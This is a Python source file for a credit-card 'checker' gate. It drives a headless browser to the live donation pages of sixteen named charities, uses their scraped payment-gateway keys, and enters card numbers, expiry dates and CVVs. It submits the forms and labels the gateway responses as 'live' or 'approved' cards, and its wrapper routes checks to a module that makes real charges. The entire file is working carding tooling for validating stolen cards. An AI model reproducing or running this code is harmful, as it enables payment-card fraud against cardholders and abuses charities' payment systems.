"""
NMI Payment Gateway - Playwright Browser-Based Auth Check
Uses headless browser to properly interact with Collect.js tokenization

This gate uses actual browser automation to:
1. Navigate to merchant payment pages
2. Fill payment forms
3. Capture tokenization responses
4. Interpret card validation results
"""

import asyncio
import re
import json
from typing import Tuple, Optional, Dict
from playwright.async_api import async_playwright, Page, TimeoutError as PlaywrightTimeout
import warnings
warnings.filterwarnings('ignore')

# NMI Merchant sites with working Collect.js forms
NMI_MERCHANTS = [
    {
        'name': 'bellalliance',
        'url': 'https://www.bellalliance.ca/payments/general/',
        'token_key': 'Gz7JfuRolKNM4Aff6zaGuT7X0mf3wtoZ',
    },
    {
        'name': 'plan_canada',
        'url': 'https://plan.ca/donate/',
        'token_key': 'b82ab40b3935c46b92587ae14ffaad45',
    },
    {
        'name': 'heartandstroke',
        'url': 'https://www.heartandstroke.ca/donate',
        'token_key': '0982345fd56c40ee831c58fd893295ae',
    },
    {
        'name': 'directrelief',
        'url': 'https://donate.directrelief.org/give/647931#!/donation/checkout',
        'token_key': '43b494c615da1ca45dd002f2f58231b1',
    },
    {
        'name': 'salvation_army',
        'url': 'https://www.salvationarmyusa.org/donate',
        'token_key': '0a7eb96805c71c026f6ef321a3bdeb00',
    },
    {
        'name': 'habitat',
        'url': 'https://www.habitat.org/donate',
        'token_key': 'F3CB38CEF836D1F0D764173AA6109A9F',
    },
    {
        'name': 'cancer',
        'url': 'https://www.cancer.org/donate',
        'token_key': 'qDXvbDLVz6dqE3VkUsNuO9GZM4sQijSG',
    },
    {
        'name': 'wounded_warrior',
        'url': 'https://www.woundedwarriorproject.org/donate',
        'token_key': '382f313b941e4193a3642420cb8ba1d6',
    },
    {
        'name': 'aclu',
        'url': 'https://www.aclu.org/donate',
        'token_key': '983a02e6851e1245019bd33d3f71b4db',
    },
    {
        'name': 'edf',
        'url': 'https://www.edf.org/donate',
        'token_key': 'f5b9d9a95337ba3be0cc9db5ce217548',
    },
    # New scraped keys
    {
        'name': 'wwf',
        'url': 'https://gifts.worldwildlife.org/gift-center/',
        'token_key': 'ZAFSYhZTWkoCAEZfVl1LcWU0HVNQBRcf',
    },
    {
        'name': 'audubon',
        'url': 'https://action.audubon.org/donate/now',
        'token_key': '18f1088ef3e8892a74f943ddaee05e3b',
    },
    {
        'name': 'nrdc',
        'url': 'https://act.nrdc.org/donate/join-us',
        'token_key': '3D7E0FB06BEA6ADB9D2A1DAD706BCB50',
    },
    {
        'name': 'hrc',
        'url': 'https://give.hrc.org/page/66048/donate/1',
        'token_key': 'c27fdabe952dfc357fe25ebf5c8897ee',
    },
    {
        'name': 'heart_org',
        'url': 'https://www2.heart.org/site/Donation2',
        'token_key': '67A1841BD83D6D6655115C9E7B545D62',
    },
    {
        'name': 'feeding_america',
        'url': 'https://give.feedingamerica.org/',
        'token_key': 'bc2136dd548e0f67755d07d9b9ecf2b7',
    },
]


async def _check_card_with_nmi_browser(
    card_num: str, card_mon: str, card_yer: str, card_cvc: str,
    merchant: Dict, timeout: int = 30000
) -> Tuple[str, bool]:
    """
    Check card using Playwright browser and NMI Collect.js
    
    Returns: (status_message, is_live)
    """
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True)
        context = await browser.new_context(
            user_agent='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            viewport={'width': 1920, 'height': 1080}
        )
        
        # Track NMI API responses
        nmi_response = {'status': None, 'message': None}
        
        async def handle_response(response):
            url = response.url
            if 'networkmerchants.com' in url or 'nmi.com' in url:
                try:
                    text = await response.text()
                    nmi_response['raw'] = text
                    
                    # Parse NMI response format
                    if 'response=' in text:
                        params = dict(x.split('=') for x in text.split('&') if '=' in x)
                        nmi_response['response'] = params.get('response', '')
                        nmi_response['responsetext'] = params.get('responsetext', '')
                        nmi_response['response_code'] = params.get('response_code', '')
                    elif 'token' in text.lower():
                        nmi_response['has_token'] = True
                except:
                    pass
        
        page = await context.new_page()
        page.on('response', handle_response)
        
        try:
            # Navigate to merchant page
            await page.goto(merchant['url'], timeout=timeout)
            await page.wait_for_load_state('networkidle', timeout=timeout)
            
            # Wait for Collect.js to load
            await asyncio.sleep(2)
            
            # Try to find and fill card fields
            # Common NMI Collect.js selectors
            card_selectors = [
                '#ccnumber', '#cc-number', '#card-number', '[name="ccnumber"]',
                'input[data-nmi="ccnumber"]', '.CollectJSInlineIframe',
            ]
            
            exp_selectors = [
                '#ccexp', '#cc-exp', '#expiry', '[name="ccexp"]',
                'input[data-nmi="ccexp"]',
            ]
            
            cvv_selectors = [
                '#cvv', '#cvc', '#cc-cvv', '[name="cvv"]',
                'input[data-nmi="cvv"]',
            ]
            
            # Check if using inline iframes (hosted fields)
            has_iframes = await page.query_selector('.CollectJSInlineIframe')
            
            if has_iframes:
                # Collect.js hosted fields - need to interact with iframes
                frames = page.frames
                for frame in frames:
                    if 'networkmerchants' in frame.url:
                        # Found NMI iframe, try to fill it
                        try:
                            card_input = await frame.query_selector('input[type="text"], input[type="tel"]')
                            if card_input:
                                await card_input.fill(card_num)
                        except:
                            pass
            else:
                # Direct input fields
                for selector in card_selectors:
                    try:
                        field = await page.query_selector(selector)
                        if field:
                            await field.fill(card_num)
                            break
                    except:
                        continue
                
                for selector in exp_selectors:
                    try:
                        field = await page.query_selector(selector)
                        if field:
                            await field.fill(f'{card_mon}/{year[-2:]}')
                            break
                    except:
                        continue
                
                for selector in cvv_selectors:
                    try:
                        field = await page.query_selector(selector)
                        if field:
                            await field.fill(card_cvc)
                            break
                    except:
                        continue
            
            # Look for submit button and click
            submit_selectors = [
                'button[type="submit"]', 'input[type="submit"]',
                '#submit', '.submit-btn', '#donate-button', '#pay-button',
                'button:has-text("Donate")', 'button:has-text("Pay")',
                'button:has-text("Submit")', 'button:has-text("Continue")',
            ]
            
            for selector in submit_selectors:
                try:
                    btn = await page.query_selector(selector)
                    if btn:
                        await btn.click()
                        break
                except:
                    continue
            
            # Wait for response
            await asyncio.sleep(3)
            
            # Check for NMI response
            if nmi_response.get('response') == '1':
                await browser.close()
                return ("APPROVED ✅ Card Authorized (NMI)", True)
            
            if nmi_response.get('response') == '2':
                text = nmi_response.get('responsetext', '').upper()
                if 'CVV' in text or 'CVV2' in text:
                    await browser.close()
                    return ("CCN LIVE ✅ CVV Mismatch (NMI)", True)
                if 'EXPIRED' in text:
                    await browser.close()
                    return ("DECLINED ❌ Expired Card", True)
                if 'INSUFFICIENT' in text or 'NSF' in text:
                    await browser.close()
                    return ("CCN LIVE ✅ Insufficient Funds (NMI)", True)
                if 'DO NOT HONOR' in text:
                    await browser.close()
                    return ("DECLINED ❌ Do Not Honor", True)
                await browser.close()
                return (f"DECLINED ❌ {text[:30]}", True)
            
            if nmi_response.get('response') == '3':
                await browser.close()
                return (f"ERROR ⚠️ {nmi_response.get('responsetext', 'Processing Error')[:30]}", False)
            
            if nmi_response.get('has_token'):
                await browser.close()
                return ("APPROVED ✅ Token Created (NMI)", True)
            
            # Check page for error messages
            page_content = await page.content()
            content_lower = page_content.lower()
            
            if 'invalid card' in content_lower or 'invalid number' in content_lower:
                await browser.close()
                return ("DECLINED ❌ Invalid Card Number", False)
            
            if 'declined' in content_lower:
                await browser.close()
                return ("DECLINED ❌ Card Declined", True)
            
            if 'cvv' in content_lower and 'error' in content_lower:
                await browser.close()
                return ("CCN LIVE ✅ CVV Error (NMI)", True)
            
            await browser.close()
            return ("DECLINED ❌ No response captured", False)
            
        except PlaywrightTimeout:
            await browser.close()
            return ("ERROR ⚠️ Timeout", False)
        except Exception as e:
            await browser.close()
            return (f"ERROR ⚠️ {str(e)[:30]}", False)


async def nmi_browser_check_async(
    card_num: str, card_mon: str, card_yer: str, card_cvc: str
) -> Tuple[str, bool]:
    """
    Check card via NMI/Braintree with REAL bank authorization.
    Uses bellalliance_charge gate which submits actual payment.
    
    NOTE: Browser tokenization alone doesn't verify with bank.
    This now uses charge flow for real authorization.
    
    Returns: (status_message, success)
    """
    # Use bellalliance charge gate for real bank authorization
    from gates.bellalliance_charge import bellalliance_charge_check
    return bellalliance_charge_check(card_num, card_mon, card_yer, card_cvc)


def nmi_browser_check(card_num: str, card_mon: str, card_yer: str, 
                      card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Synchronous wrapper for NMI browser check
    
    Returns: (status_message, success)
    """
    try:
        return asyncio.run(nmi_browser_check_async(card_num, card_mon, card_yer, card_cvc))
    except RuntimeError:
        # Event loop already running
        loop = asyncio.get_event_loop()
        return loop.run_until_complete(
            nmi_browser_check_async(card_num, card_mon, card_yer, card_cvc)
        )


def health_check() -> bool:
    """Quick health check"""
    try:
        import playwright
        return True
    except:
        return False
